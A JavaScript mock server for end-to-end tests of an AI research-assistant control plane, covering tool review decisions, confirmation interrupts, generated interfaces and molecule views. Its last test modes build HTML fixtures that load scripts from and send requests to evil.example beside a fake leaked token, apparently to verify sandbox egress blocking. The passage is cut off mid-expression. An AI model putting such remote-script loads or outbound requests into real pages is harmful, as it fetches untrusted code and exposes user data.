// Scripted mock of the control-plane API + SSE stream for Playwright E2E.
// No database, Redis, runtime or MCP services are required: it reproduces the key
// path (login -> streaming reply -> tool call -> auto_review escalate -> confirm ->
// same-session revision plus read-only historical lineage).
import { readFileSync } from "node:fs";
import http from "node:http";

const PORT = Number(process.env.MOCK_API_PORT || 8000);
const BASE_COMPONENTS = [
  { name: "碳酸乙烯酯", role: "solvent", ratio: 0.3 },
  { name: "碳酸甲乙酯", role: "solvent", ratio: 0.45 },
  { name: "氟代碳酸乙烯酯", role: "additive", ratio: 0.05 },
  { name: "六氟磷酸锂", role: "lithium_salt", ratio: 0.2 },
];

const conformerFixture = JSON.parse(
  readFileSync(new URL("./fixtures/conformer-samples.json", import.meta.url), "utf-8"),
);
const conformerQueryOutput = {
  schema_version: "1",
  ok: true,
  results: [conformerFixture.ethanol.results[0], conformerFixture.aspirin.results[0]],
  valid_count: 2,
  invalid_count: 0,
  summary: "共计算 2 个分子，成功 2 个，无效 0 个",
};
const THREE_D_VIEW_HTML =
  "<div id='viewer' style='width:100%;height:320px'></div>" +
  "<p id='status'>正在读取构象数据…</p>" +
  "<script src='https://unpkg.com/3dmol@2.4.2/build/3Dmol-min.js'></script>" +
  "<script>var data=window.__SEXTANS_DATA__||{records:[]};var record=data.records[0];" +
  "var output=record&&record.data?record.data.output:null;" +
  "var item=output&&output.results?output.results[0]:null;var conformer=item&&item.conformer;" +
  "var statusNode=document.getElementById('status');" +
  "if(!conformer||!conformer.atoms||!conformer.atoms.length){" +
  "statusNode.textContent=(item&&item.conformer_error?item.conformer_error.message:'')" +
  "||'该分子暂无可用的权威构象数据';" +
  "}else{statusNode.textContent=item.molecular_formula+'：'+conformer.atoms.length" +
  "+' 个原子，'+conformer.bonds.length+' 个键（权威构象，种子 '+conformer.seed+'）';" +
  "if(typeof $3Dmol!=='undefined'){" +
  "var atoms=conformer.atoms.map(function(a){return {elem:a.element,x:a.x,y:a.y,z:a.z};});" +
  "var bonds=conformer.bonds.map(function(b){return {a:b.a,b:b.b,order:b.order};});" +
  "var viewer=$3Dmol.createViewer('viewer',{backgroundColor:'white'});" +
  "viewer.addModel(JSON.stringify({atoms:atoms,bonds:bonds}),'json');" +
  "viewer.setStyle({stick:{radius:0.14}});viewer.zoomTo();viewer.render();}}</script>";

const now = () => new Date().toISOString();
const users = {
  member: {
    id: "u1", tenant_id: "t1", username: "lin", display_name: "林工", role: "member",
  },
  viewer: {
    id: "v1", tenant_id: "t1", username: "viewer", display_name: "访客", role: "viewer",
  },
  admin: {
    id: "a1", tenant_id: "t1", username: "admin", display_name: "管理账号", role: "admin",
  },
};
let currentUser = null;
let eventSeq = 0;
let messageSeq = 0;
let sessionSeq = 1;

const sessions = new Map();
const messages = new Map();
const artifacts = new Map();
const handoffs = [];
const events = new Map();
const sseClients = new Map();
const hotNotes = new Map();
const teammatesBySession = new Map();
const teamBoards = new Map();
const pendingConfirmations = new Map();
const rawArchiveStatuses = new Map();
const rawArchiveAnomalies = new Map();
const rawArchiveRecords = new Map();
const memoryIndexes = new Map();

function emptyHotNote(sessionId) {
  return { schema_version: "1", ok: true, session_id: sessionId, version: 0, note: null };
}

function hotNote(sessionId) {
  return hotNotes.get(sessionId) || emptyHotNote(sessionId);
}

function createSessionRecord(overrides = {}) {
  const id = overrides.id || `s${++sessionSeq}`;
  const record = {
    id,
    tenant_id: "t1",
    user_id: overrides.user_id || currentUser?.id || "u1",
    kind: "research_task",
    stage: null,
    history_completeness: "not_declared",
    title: "高镍三元电解液添加剂筛查",
    status: "active",
    review_mode: "auto",
    run_state: "idle",
    active_run_id: null,
    waiting_for: [],
    last_event_id: null,
    depth: 0,
    parent_session_id: null,
    handoff_id: null,
    read_only: false,
    created_at: now(),
    updated_at: now(),
    last_message_at: null,
    ...overrides,
  };
  sessions.set(id, record);
  if (!messages.has(id)) messages.set(id, []);
  if (!artifacts.has(id)) artifacts.set(id, []);
  if (!events.has(id)) events.set(id, []);
  if (!teammatesBySession.has(id)) teammatesBySession.set(id, []);
  if (!teamBoards.has(id)) teamBoards.set(id, { tasks: [], messages: [] });
  if (!pendingConfirmations.has(id)) pendingConfirmations.set(id, []);
  if (!memoryIndexes.has(id)) memoryIndexes.set(id, []);
  if (!rawArchiveRecords.has(id)) rawArchiveRecords.set(id, []);
  if (!rawArchiveAnomalies.has(id)) rawArchiveAnomalies.set(id, []);
  if (!rawArchiveStatuses.has(id)) {
    rawArchiveStatuses.set(id, {
      record_count: 0, archive: "not_declared", prompt_trimmed: false, raw_missing: true,
      last_sequence: null, anomaly_count: 0, pending_count: 0, limited_count: 0,
      object_incomplete: false, historical_limited: false,
    });
  }
  return record;
}

function rawRecord(id, sessionId, sequence, kind, payload) {
  const payloadText = JSON.stringify(payload);
  return {
    id, tenant_id: "t1", session_id: sessionId, user_id: "u1", run_id: `run-${sequence}`,
    sequence, actor_kind: "main_assistant", actor_id: "main", role: "member", kind,
    payload, payload_text: payloadText, sha256: "a".repeat(64), source: "raw_runtime",
    integrity: "complete", integrity_verified: true, history_completeness: "complete",
    correlation_id: null, causation_id: null, references: [], created_at: now(),
  };
}

function canWriteSession(session) {
  return Boolean(session && currentUser && currentUser.role !== "viewer" &&
    session.tenant_id === currentUser.tenant_id && session.user_id === currentUser.id);
}

function rejectForbidden(res) {
  return sendJson(res, 403, { code: "FORBIDDEN", message: "forbidden" });
}

function upsertTeammate(sessionId, overrides = {}) {
  const list = teammatesBySession.get(sessionId) || [];
  const teammateId = overrides.id || "tm1";
  const existing = list.find((item) => item.id === teammateId);
  const teammate = {
    id: teammateId, research_task_id: sessionId, actor_id: `teammate:${teammateId}`, name: "调查员甲",
    task: "独立核对成膜添加剂证据", tools: [], context_refs: [], raw_record_refs: [],
    status: "created", result: null, error: null, run_id: null,
    created_at: now(), updated_at: now(), ...existing, ...overrides,
  };
  if (existing) {
    Object.assign(existing, teammate, { updated_at: now() });
  } else {
    list.push(teammate);
    teammatesBySession.set(sessionId, list);
  }
  return existing || teammate;
}

function updateBoardTask(sessionId, task) {
  const board = teamBoards.get(sessionId) || { tasks: [], messages: [] };
  const index = board.tasks.findIndex((item) => item.id === task.id);
  if (index >= 0) board.tasks[index] = task;
  else board.tasks.push(task);
  teamBoards.set(sessionId, board);
  return task;
}

function storePendingConfirmation(sessionId, data) {
  const list = pendingConfirmations.get(sessionId) || [];
  const item = {
    confirmation_id: `conf-${data.interrupt_id}`,
    interrupt_id: data.interrupt_id,
    run_id: data.run_id,
    actor_kind: data.actor_kind || "main_assistant",
    actor_id: data.actor_id || "main",
    version: data.version || 1,
    reviews: data.reviews || [],
  };
  pendingConfirmations.set(
    sessionId,
    [...list.filter((entry) => entry.interrupt_id !== item.interrupt_id), item],
  );
}

function clearPendingConfirmation(sessionId, interruptId) {
  pendingConfirmations.set(
    sessionId,
    (pendingConfirmations.get(sessionId) || []).filter((item) => item.interrupt_id !== interruptId),
  );
}

function resetState() {
  for (const clients of sseClients.values()) {
    for (const client of clients) {
      try {
        client.end();
      } catch {
        // ignore closed connections
      }
    }
  }
  sseClients.clear();
  sessions.clear();
  messages.clear();
  artifacts.clear();
  events.clear();
  handoffs.length = 0;
  eventSeq = 0;
  messageSeq = 0;
  sessionSeq = 1;
  currentUser = null;
  hotNotes.clear();
  teammatesBySession.clear();
  teamBoards.clear();
  pendingConfirmations.clear();
  rawArchiveStatuses.clear();
  rawArchiveAnomalies.clear();
  rawArchiveRecords.clear();
  memoryIndexes.clear();
  createSessionRecord({ id: "s1" });
  rawArchiveStatuses.set("s1", {
    record_count: 2, archive: "complete", prompt_trimmed: false, raw_missing: false,
    last_sequence: 2, anomaly_count: 0, pending_count: 0, limited_count: 0,
    object_incomplete: false, historical_limited: false,
  });
  rawArchiveRecords.set("s1", [
    rawRecord("r1", "s1", 1, "domain.validation.completed", { ok: true, status: "passed" }),
    rawRecord("r2", "s1", 2, "memory.hot_note.updated", { version: 1 }),
  ]);
  hotNotes.set("s1", {
    schema_version: "1", ok: true, session_id: "s1", version: 1,
    note: {
      schema_version: "1", revision_id: "0190f000-0000-7000-8000-0000000000e1",
      tenant_id: "t1", session_id: "s1", version: 1,
      content: { goal: "验证低温配方", hotspots: ["离子电导率"], hypotheses: [], unresolved_questions: [], retrieval_manual: "SELECT 仅作为笔记", source_refs: [] },
      content_sha256: "a".repeat(64), previous_sha256: null, author_id: "u1",
      created_at: now(), provenance: "agent_summary",
    },
  });
  artifacts.get("s1").push({
    id: "art-1",
    tenant_id: "t1",
    session_id: "s1",
    artifact_type: "molecule_candidates",
    title: "候选分子（2 个）",
    summary: "已按 HOMO 能级排序",
    payload: {
      candidates: [
        {
          molecule_id: "M-001",
          name: "1,3-丙烷磺酸内酯",
          properties: { homo_ev: -6.8 },
          rank: 1,
          rationale: "成膜性能好",
        },
        {
          molecule_id: "M-002",
          name: "碳酸亚乙烯酯",
          properties: { homo_ev: -7.3 },
          rank: 2,
          rationale: "常用成膜添加剂",
        },
      ],
      criteria: { weights: { homo_ev: -1.0 } },
    },
    object_key: null,
    status: "pending_review",
    created_at: now(),
    updated_at: null,
    refs: ["art-1", "literature-1"],
    revision: 1,
    supersedes_artifact_id: null,
  });
  const legacyRoot = createSessionRecord({
    id: "legacy-root",
    kind: "legacy_stage",
    stage: "molecule",
    title: "历史高镍三元电解液添加剂筛查",
    read_only: true,
  });
  const legacyChild = createSessionRecord({
    id: "legacy-child",
    kind: "legacy_stage",
    stage: "formulation",
    title: "历史高镍三元电解液添加剂筛查 · 配方筛查",
    read_only: true,
    parent_session_id: legacyRoot.id,
    depth: 1,
    handoff_id: "history-handoff",
  });
  const legacyFailed = createSessionRecord({
    ...legacyChild,
    id: "legacy-failed",
    title: "历史初始化失败的配方筛查",
    status: "initializing_failed",
    handoff_id: "history-failed-handoff",
  });
  artifacts.set(legacyRoot.id, artifacts.get("s1").map((item) => ({
    ...item, id: "history-artifact", session_id: legacyRoot.id,
  })));
  for (const [id, child, instruction] of [
    ["history-handoff", legacyChild, "历史交接"],
    ["history-failed-handoff", legacyFailed, "历史初始化失败"],
  ]) {
    handoffs.push({
      id, handoff_id: id, tenant_id: "t1", from_session_id: legacyRoot.id,
      to_session_id: child.id, from_stage: "molecule", to_stage: "formulation",
      instruction, prompt: "基于历史候选分子筛选配方。",
      payload: { candidates: [], criteria: {}, evidence_refs: [] },
      artifact_refs: ["history-artifact"], suggested_skills: ["formulation_screening"],
      redaction_notes: [], status: "confirmed", created_by: "u1", created_at: now(),
      confirmed_at: now(), idempotency_key: `idem-${id}`, schema_version: "1",
    });
  }
  appendAssistantMessage(legacyChild.id, "已根据交接文档开始配方筛查。");
}

resetState();

function sendJson(res, status, body) {
  if (status === 204) {
    res.writeHead(204);
    res.end();
    return;
  }
  const payload = JSON.stringify(body);
  res.writeHead(status, {
    "Content-Type": "application/json; charset=utf-8",
    "Content-Length": Buffer.byteLength(payload),
  });
  res.end(payload);
}

function readBody(req) {
  return new Promise((resolve) => {
    const chunks = [];
    req.on("data", (chunk) => chunks.push(chunk));
    req.on("end", () => {
      const raw = Buffer.concat(chunks).toString("utf-8");
      if (!raw) return resolve({});
      try {
        resolve(JSON.parse(raw));
      } catch {
        resolve({});
      }
    });
  });
}

const delay = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

function emit(sessionId, type, data) {
  const event = {
    schema_version: "1.0",
    id: String(++eventSeq),
    type,
    session_id: sessionId,
    data,
    created_at: now(),
  };
  const list = events.get(sessionId) || [];
  list.push(event);
  events.set(sessionId, list);
  const session = sessions.get(sessionId);
  if (session) {
    session.last_event_id = event.id;
    session.updated_at = now();
  }
  for (const client of sseClients.get(sessionId) || []) {
    client.write(`id: ${event.id}\ndata: ${JSON.stringify(event)}\n\n`);
  }
  return event;
}

function appendAssistantMessage(sessionId, text, eventId) {
  const list = messages.get(sessionId) || [];
  const message = {
    id: `m-${++messageSeq}`,
    session_id: sessionId,
    seq: list.length + 1,
    role: "assistant",
    content: [{ type: "text", text }],
    artifact_refs: [],
    skill_activations: [],
    status: "completed",
    event_id: eventId || null,
    created_at: now(),
  };
  list.push(message);
  messages.set(sessionId, list);
  return message;
}

function appendUserMessage(sessionId, text) {
  const list = messages.get(sessionId) || [];
  const message = {
    id: `m-${++messageSeq}`,
    session_id: sessionId,
    seq: list.length + 1,
    role: "user",
    content: [{ type: "text", text }],
    artifact_refs: [],
    skill_activations: [],
    status: "completed",
    event_id: null,
    created_at: now(),
  };
  list.push(message);
  messages.set(sessionId, list);
  const session = sessions.get(sessionId);
  if (session) {
    session.last_message_at = now();
    session.updated_at = now();
  }
  return message;
}

function batchInput() {
  return {
    smiles: Array.from({ length: 25 }, (_, index) => `C${index}`),
    properties: ["molecular_weight", "logp"],
  };
}

async function runEscalateScript(sessionId, runId) {
  const input = batchInput();
  const reason = "批量计算大量分子的物性，超出常规查询范围，需您确认";
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  await delay(40);
  emit(sessionId, "message.delta", { run_id: runId, delta: "正在检索化合物库，" });
  await delay(80);
  emit(sessionId, "message.delta", { run_id: runId, delta: "并计算候选分子物性…" });
  await delay(80);
  emit(sessionId, "review.decided", {
    tenant_id: "t1",
    tool_call_id: "call-1",
    tool_name: "compute_properties",
    mcp_server: "properties",
    input,
    decision: "escalate",
    reason,
    rule: "classifier",
    review_mode: "auto",
  });
  await delay(40);
  const gate = {
    tenant_id: "t1",
    run_id: runId,
    interrupt_id: "int-1",
    reviews: [
      {
        tool_call_id: "call-1",
        tool_name: "compute_properties",
        mcp_server: "properties",
        input,
        reason,
      },
    ],
  };
  emit(sessionId, "interrupt.requested", gate);
  storePendingConfirmation(sessionId, gate);
  const session = sessions.get(sessionId);
  if (session) session.run_state = "interrupted";
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "interrupted" });
}

let asyncBlock;
let releaseAsync;

async function runAsyncScript(sessionId, runId, failed = false) {
  const operationId = `operation-${runId}`;
  const sessionRecord = sessions.get(sessionId);
  if (sessionRecord) {
    sessionRecord.run_state = "running";
    sessionRecord.active_run_id = runId;
  }
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  emit(sessionId, "operation.started", {
    run_id: runId, tenant_id: "t1", operation_id: operationId,
    tool_call_id: `call-${runId}`, tool_name: "compute_properties", correlation_id: runId,
  });
  await delay(80);
  emit(sessionId, "operation.waiting", {
    run_id: runId, tenant_id: "t1", operation_ids: [operationId],
  });
  const waitingSession = sessions.get(sessionId);
  waitingSession.waiting_for = [{ operation_id: operationId }];
  waitingSession.run_state = "waiting";
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "waiting" });
  emit(sessionId, "run.completed", { run_id: runId, status: "waiting" });
  await (asyncBlock ?? delay(900));
  if (sessions.get(sessionId) !== waitingSession || waitingSession.run_state === "cancelled") return;
  const terminal = emit(sessionId, "operation.completed", {
    run_id: runId, tenant_id: "t1", operation_id: operationId,
    tool_call_id: `call-${runId}`, tool_name: "compute_properties", correlation_id: runId,
    status: failed ? "failed" : "completed",
    output: failed ? null : { ok: true, answer: 42 },
    error: failed ? { code: "DETERMINISTIC_FAILURE", message: "确定性异步核验失败" } : null,
  });
  // At-least-once delivery must not duplicate the visible terminal operation.
  for (const client of sseClients.get(sessionId) || []) {
    client.write(`id: ${terminal.id}\ndata: ${JSON.stringify(terminal)}\n\n`);
  }
  const text = failed ? "异步操作失败：确定性异步核验失败。" : "确定性异步核验已完成，计算结果为 42。";
  const finished = sessions.get(sessionId);
  finished.waiting_for = [];
  finished.run_state = "idle";
  finished.active_run_id = null;
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "idle" });
  const completed = emit(sessionId, "message.completed", {
    run_id: runId, tenant_id: "t1", role: "assistant",
    content: [{ type: "text", text }], status: "completed",
  });
  appendAssistantMessage(sessionId, text, completed.id);
  emit(sessionId, "run.completed", { run_id: runId, status: "completed" });
}

async function runDenyScript(sessionId, runId) {
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  await delay(40);
  emit(sessionId, "message.delta", { run_id: runId, delta: "正在校验查询权限…" });
  await delay(60);
  emit(sessionId, "review.decided", {
    tenant_id: "t1",
    tool_call_id: "call-deny",
    tool_name: "validate_formulation",
    mcp_server: "formulation",
    input: { components: BASE_COMPONENTS },
    decision: "deny",
    reason: "该查询不在当前已启用能力允许的范围内",
    rule: "capability_whitelist",
    review_mode: "auto",
  });
  await delay(40);
  const text = "该查询超出当前已启用能力的范围，已拒绝执行。";
  emit(sessionId, "message.delta", { run_id: runId, delta: text });
  await delay(40);
  const resumeSession = sessions.get(sessionId);
  resumeSession.waiting_for = [];
  resumeSession.run_state = "idle";
  resumeSession.active_run_id = null;
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "idle" });
  const completed = emit(sessionId, "message.completed", {
    run_id: runId,
    tenant_id: "t1",
    role: "assistant",
    content: [{ type: "text", text }],
    status: "completed",
  });
  appendAssistantMessage(sessionId, text, completed.id);
  emit(sessionId, "run.completed", { run_id: runId, status: "completed" });
}

async function runInterfaceScript(sessionId, runId, mode) {
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  const toolCallId = `call-${runId}`;
  const program = mode === "degraded"
    ? 'root = Col([widget])\nwidget = UnknownWidget("降级测试")'
    : 'root = Col([title, table])\ntitle = Title("候选分子")\ntable = Table(["名称", "SMILES"], [["候选 A", "CCO"], ["候选 B", "CCN"]])';
  const descriptor = {
    schema_version: "sextans.interface.v1",
    kind: "openui_lang",
    library: "@openuidev/intelligent-ui-library",
    library_version: "0.0.7",
    program,
  };
  const presentation = {
    decision: "allow",
    reason: "界面描述符合受控组件与确定性要求",
    rule: "presentation_rules",
    code: null,
  };
  const base = {
    tenant_id: "t1", tool_call_id: toolCallId, tool_name: "generate_interface",
    mcp_server: "runtime", input: { descriptor },
  };
  const output = { ok: true, interface_id: toolCallId, schema_version: "1", descriptor, presentation };
  emit(sessionId, "review.decided", { ...base, decision: "allow", reason: presentation.reason,
    rule: presentation.rule, review_mode: "auto", presentation });
  emit(sessionId, "tool_call.started", { ...base, review_result: "allow" });
  emit(sessionId, "tool_call.completed", { ...base, status: "success", output,
    error: null, duration_ms: 6, review_result: "allow" });
  const records = rawArchiveRecords.get(sessionId) || [];
  const sequence = records.length + 1;
  records.push(rawRecord(`raw-${toolCallId}`, sessionId, sequence, "tool.result", {
    tool_call_id: toolCallId, tool_name: "generate_interface", status: "success", output,
  }));
  rawArchiveRecords.set(sessionId, records);
  rawArchiveStatuses.set(sessionId, {
    record_count: records.length, archive: "complete", prompt_trimmed: false, raw_missing: false,
    last_sequence: sequence, anomaly_count: 0, pending_count: 0, limited_count: 0,
    object_incomplete: false, historical_limited: false,
  });
  emit(sessionId, "interface.generated", { tenant_id: "t1", interface_id: toolCallId,
    tool_call_id: toolCallId, descriptor, ...presentation });
  const text = mode === "degraded" ? "已生成界面，但内容不符合受控要求，已降级为文字说明。"
    : "已通过受控组件生成候选分子界面。";
  await runSimpleReplyScript(sessionId, runId, text);
}

function recordFreeViewQuery(sessionId, toolCallId, output) {
  const base = {
    tenant_id: "t1", tool_call_id: toolCallId, tool_name: "search_literature",
    mcp_server: "literature", input: { query: "候选分子" },
  };
  emit(sessionId, "tool_call.started", { ...base, review_result: "allow" });
  emit(sessionId, "tool_call.completed", { ...base, status: "success", output,
    error: null, duration_ms: 4, review_result: "allow" });
  const records = rawArchiveRecords.get(sessionId) || [];
  const sequence = records.length + 1;
  records.push(rawRecord(`raw-${toolCallId}`, sessionId, sequence, "tool.result", {
    tool_call_id: toolCallId, tool_name: "search_literature", status: "success", output,
  }));
  rawArchiveRecords.set(sessionId, records);
  rawArchiveStatuses.set(sessionId, {
    record_count: records.length, archive: "complete", prompt_trimmed: false, raw_missing: false,
    last_sequence: sequence, anomaly_count: 0, pending_count: 0, limited_count: 0,
    object_incomplete: false, historical_limited: false,
  });
}

function appendRawArchive(sessionId, recordId, payload) {
  const records = rawArchiveRecords.get(sessionId) || [];
  const sequence = records.length + 1;
  records.push(rawRecord(recordId, sessionId, sequence, "tool.result", payload));
  rawArchiveRecords.set(sessionId, records);
  rawArchiveStatuses.set(sessionId, {
    record_count: records.length, archive: "complete", prompt_trimmed: false, raw_missing: false,
    last_sequence: sequence, anomaly_count: 0, pending_count: 0, limited_count: 0,
    object_incomplete: false, historical_limited: false,
  });
}

function recordQueryDisplayQuery(sessionId, toolCallId, toolName, mcpServer, input, output) {
  const base = { tenant_id: "t1", tool_call_id: toolCallId, tool_name: toolName, mcp_server: mcpServer };
  emit(sessionId, "review.decided", {
    ...base, input, decision: "allow", reason: "常规查询，符合当前任务范围",
    rule: "classifier", review_mode: "auto",
  });
  emit(sessionId, "tool_call.started", { ...base, input, review_result: "allow" });
  emit(sessionId, "tool_call.completed", { ...base, status: "success", output,
    error: null, duration_ms: 6, review_result: "allow" });
  appendRawArchive(sessionId, `raw-${toolCallId}`, {
    tool_call_id: toolCallId, tool_name: toolName, status: "success", output,
  });
}

async function runQueryRecordDisplayScript(sessionId, runId, mode) {
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  const interfaceId = `call-${runId}-view`;
  let queryId;
  let html;
  let descriptor;
  let presentation;
  if (mode === "degraded") {
    queryId = "call-query-degrade";
    recordQueryDisplayQuery(sessionId, queryId, "search_compounds", "compound",
      { query: "碳酸乙烯酯", top_k: 5 }, {
        ok: true,
        schema_version: "1",
        items: [{
          compound_id: "c1", name: "碳酸乙烯酯", cas_number: "96-49-1",
          smiles: "C1COC(=O)O1", molecular_formula: "C3H4O3", molecular_weight: 88.06,
        }],
        validation: {
          status: "failed",
          scope: { domain: "compound", covered: ["compound.exists"], limitations: ["仅当前编码规则"] },
          violations: [{ code: "name-mismatch", message: "结构式与名称不一致" }],
        },
        summary: "检索「碳酸乙烯酯」共命中 1 个化合物",
      });
    html =
      '<div id="rows"></div><script>' +
      'var d=window.__SEXTANS_DATA__;var r=d&&d.records&&d.records[0]?d.records[0].data:null;' +
      'var items=(r&&r.output&&r.output.items)||[];var ul=document.createElement("ul");' +
      'for(var i=0;i<items.length;i++){var li=document.createElement("li");' +
      'li.textContent=items[i].name+"｜"+items[i].smiles;ul.appendChild(li);}' +
      'document.getElementById("rows").appendChild(ul);' +
      '</script>';
    presentation = {
      decision: "downgrade",
      reason: "本轮展示不适合完整渲染，已降级为原有表格",
      rule: "presentation_classifier",
      code: null,
    };
  } else {
    queryId = "call-query-view";
    recordQueryDisplayQuery(sessionId, queryId, "search_knowledge", "knowledge",
      { query: "成膜添加剂", top_k: 8 }, {
        ok: true,
        schema_version: "1",
        query: "成膜添加剂",
        total: 2,
        passages: [
          {
            passage_id: "p1", corpus_id: "c1", source_type: "literature",
            title: "高镍三元正极电解液成膜添加剂研究进展",
            authors_or_assignee: "张伟, 李娜", year: 2023,
            identifier: "10.1000/sextans.2023.001",
            locator: { page: 3, section: "2 成膜添加剂作用机理" },
            excerpt: "碳酸亚乙烯酯（VC）在正极表面优先氧化，形成致密的正极电解质界面膜。",
            score: 0.82,
          },
          {
            passage_id: "p2", corpus_id: "c2", source_type: "patent",
            title: "一种高镍三元锂电池电解液及添加剂",
            authors_or_assignee: "宁德时代新能源科技股份有限公司", year: 2022,
            identifier: "CN114123456A",
            locator: { section: "实施例 1" },
            excerpt: "电解液包含质量分数为 1% 的碳酸亚乙烯酯。",
            score: 0.64,
          },
        ],
        validation: {
          status: "passed_with_warnings",
          scope: { domain: "knowledge", covered: ["passage.locator"], limitations: ["仅当前编码规则"] },
          warnings: [{ code: "locator-partial", message: "第 2 条文献缺少页码，已保留原文位置" }],
        },
        summary: "检索「成膜添加剂」共命中 2 条文献依据",
      });
    html =
      '<div id="evidence">加载中</div><script>' +
      'var d=window.__SEXTANS_DATA__;var r=d&&d.records&&d.records[0]?d.records[0].data:null;' +
      'var list=(r&&r.output&&r.output.passages)||[];var ul=document.createElement("ul");' +
      'for(var i=0;i<list.length;i++){var p=list[i];var li=document.createElement("li");' +
      'var loc=p.locator&&p.locator.page?("第 "+p.locator.page+" 页"):(p.locator&&p.locator.section||"");' +
      'li.textContent=p.title+"｜"+p.identifier+"｜"+loc+"｜"+p.excerpt;ul.appendChild(li);}' +
      'document.getElementById("evidence").appendChild(ul);' +
      '</script>';
    presentation = {
      decision: "allow",
      reason: "界面描述符合受控组件与确定性要求",
      rule: "presentation_rules",
      code: null,
    };
  }
  descriptor = {
    schema_version: "sextans.interface.v1",
    kind: "openui_lang",
    library: "@openuidev/intelligent-ui-library",
    library_version: "0.0.7",
    program: `root = Col([view])\nview = HtmlView(${JSON.stringify(html)}, "query_record:${queryId}", 300, "查询记录视图")`,
  };
  const base = {
    tenant_id: "t1", tool_call_id: interfaceId, tool_name: "generate_interface",
    mcp_server: "runtime", input: { descriptor },
  };
  const output = { ok: true, interface_id: interfaceId, schema_version: "1", descriptor, presentation };
  emit(sessionId, "review.decided", { ...base, decision: "allow", reason: presentation.reason,
    rule: presentation.rule, review_mode: "auto", presentation });
  emit(sessionId, "tool_call.started", { ...base, review_result: "allow" });
  emit(sessionId, "tool_call.completed", { ...base, status: "success", output,
    error: null, duration_ms: 6, review_result: "allow" });
  appendRawArchive(sessionId, `raw-${interfaceId}`, {
    tool_call_id: interfaceId, tool_name: "generate_interface", status: "success", output,
  });
  emit(sessionId, "interface.generated", { tenant_id: "t1", interface_id: interfaceId,
    tool_call_id: interfaceId, descriptor, ...presentation });
  await runSimpleReplyScript(sessionId, runId, mode === "degraded"
    ? "查询记录展示已降级为原有表格。"
    : "已根据权威查询记录生成文献依据视图。");
}

function recordConformerQuery(sessionId, toolCallId, output) {
  const base = {
    tenant_id: "t1", tool_call_id: toolCallId, tool_name: "compute_properties",
    mcp_server: "properties",
    input: {
      smiles: ["CCO", "CC(=O)Oc1ccccc1C(=O)O"],
      properties: ["molecular_weight", "logp"],
      include_conformer: true,
    },
  };
  emit(sessionId, "tool_call.started", { ...base, review_result: "allow" });
  emit(sessionId, "tool_call.completed", {
    ...base, status: "success", output, error: null, duration_ms: 12, review_result: "allow",
  });
  appendRawArchive(sessionId, `raw-${toolCallId}`, {
    tool_call_id: toolCallId,
    tool_name: "compute_properties",
    status: "success",
    output: {
      schema_version: "mcp.tool-result.v1",
      data: output,
      declarations: [
        {
          type: "memory.index.suggested",
          reason: "保留可复现的确定性物性计算依据",
          summary: output.summary,
          tags: ["properties", "deterministic"],
          operation: { tool_name: "compute_properties" },
        },
      ],
    },
  });
}

async function runFreeViewScript(sessionId, runId, mode) {
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  const toolCallId = `call-${runId}`;
  const pinned = "https://cdn.jsdelivr.net/npm/three@0.160.0/build/three.module.js";
  const queryOutput = {
    items: [{ name: "候选 A", logP: -0.31 }],
    token: "sk-should-not-leak",
  };
  if (mode === "valid" || mode === "autosend" || mode === "egress" || mode === "multi-ref") {
    recordFreeViewQuery(sessionId, "q1", queryOutput);
  }
  if (mode === "multi-ref") {
    recordFreeViewQuery(sessionId, "q2", { items: [{ name: "候选 B", logP: -0.52 }] });
  }
  const conformerId = `call-3d-${runId}`;
  let html;
  if (mode === "3d") {
    recordConformerQuery(sessionId, conformerId, conformerQueryOutput);
    html = THREE_D_VIEW_HTML;
  } else if (mode === "3d-missing-conformer") {
    recordConformerQuery(sessionId, conformerId, {
      ...conformerQueryOutput,
      results: [
        {
          ...conformerQueryOutput.results[0],
          conformer: null,
          conformer_error: { code: "embedding_failed", message: "无法生成分子构象" },
        },
      ],
      valid_count: 1,
      summary: "共计算 1 个分子，成功 1 个，无效 0 个",
    });
    html = THREE_D_VIEW_HTML;
  } else if (mode === "3d-missing-record") {
    html = THREE_D_VIEW_HTML;
  } else if (mode === "3d-inline-atoms") {
    html =
      "<div id='viewer'></div><script src='https://unpkg.com/3dmol@2.4.2/build/3Dmol-min.js'></script>" +
      "<script>var atoms=[[\"C\",0,0,0],[\"O\",1,0,0]];" +
      "var v=$3Dmol.createViewer('viewer');" +
      "atoms.forEach(function(a){v.addAtom({elem:a[0],x:a[1],y:a[2],z:a[3]});});" +
      "v.zoomTo();v.render();</script>";
  } else if (mode === "3d-smiles-geometry") {
    html =
      "<div id='viewer'></div><script src='https://unpkg.com/3dmol@2.4.2/build/3Dmol-min.js'></script>" +
      "<script>var s=window.__SEXTANS_DATA__.records[0].data.output.results[0].smiles;" +
      "var v=$3Dmol.createViewer('viewer');v.addModel(s,'smi');" +
      "v.setStyle({stick:{}});v.zoomTo();v.render();</script>";
  } else if (mode === "missing-ref") {
    html = '<p>缺少引用</p>';
  } else if (mode === "nonpinned") {
    html = '<script src="https://evil.example/from-literal.js"></script><p>非法地址</p>';
  } else if (mode === "nonpinned-query") {
    html = '<script src="' + pinned + '?x=1"></script><p>字面量查询参数</p>';
  } else if (mode === "nonpinned-fragment") {
    html = '<link rel="stylesheet" href="https://unpkg.com/3dmol@2.4.2/build/3Dmol-min.js#x"><p>字面量片段</p>';
  } else if (mode === "egress") {
    html =
      '<div id="out">running</div><script>' +
      `var PINNED="${pinned}";var out=[];` +
      'function attempt(name, fn){try{fn();out.push(name+"=ok")}catch(e){out.push(name+"=blocked")}}' +
      'attempt("xhr",function(){var x=new XMLHttpRequest();x.open("GET","https://"+"evil.example/xhr");x.send()});' +
      'attempt("script-nonpinned",function(){var s=document.createElement("script");s.src="https://"+"evil.example/x.js";document.body.appendChild(s)});' +
      'attempt("script-wrong-path",function(){var s=document.createElement("script");s.src="https://"+"cdn.jsdelivr.net/npm/three@0.160.0/build/other.js";document.body.appendChild(s)});' +
